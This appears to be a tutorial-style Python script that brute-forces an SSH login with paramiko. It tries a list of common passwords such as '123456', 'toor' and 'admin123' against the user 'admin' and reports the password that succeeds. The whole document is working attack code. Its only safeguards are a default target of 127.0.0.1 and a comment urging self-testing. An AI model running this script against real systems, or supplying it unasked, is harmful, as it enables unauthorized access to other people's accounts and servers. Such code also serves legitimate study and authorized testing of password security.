import paramiko
import socket
import time

def ssh_brute_force(target_ip, username, password_list):
    print(f"[*] Starting Brute Force on {target_ip} user: {username}")
    
    # Loop through every password in our list
    for password in password_list:
        
        # 1. Initialize the SSH Client
        client = paramiko.SSHClient()
        
        # 2. Policy: Automatically add the server's host key (avoids "Are you sure?" prompts)
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        
        try:
            # 3. Try to connect
            # timeout=3 means "If it takes > 3 seconds, assume it failed"
            client.connect(target_ip, username=username, password=password, timeout=3)
            
            # --- IF WE GET HERE, IT WORKED! ---
            print(f"\n[+] SUCCESS! Password Found: {password}")
            client.close()
            return True # Stop the function
            
        except paramiko.AuthenticationException:
            # This is the "Wrong Password" error. We just catch it and continue.
            print(f"[-] Failed: {password}")
            
        except socket.error:
            # This means the server is down or blocking us
            print(f"[-] Connection Error (Server down?)")
            break
            
        except Exception as e:
            print(f"[-] Error: {e}")
            
        finally:
            client.close()
            
        # Optional: Sleep to be polite and not crash the server
        time.sleep(0.5)

    print("\n[*] Password list finished. No luck.")
    return False

# --- CONFIGURATION ---
# TARGET: Use '127.0.0.1' to test yourself, ONLY if you have SSH enabled.
target = "127.0.0.1" 
user = "admin" # The username we are guessing for

# The "Dictionary" of passwords to try
passwords = [
    "123456",
    "password",
    "admin",
    "root",
    "toor",
    "secret",
    "admin123"
]

ssh_brute_force(target, user, passwords)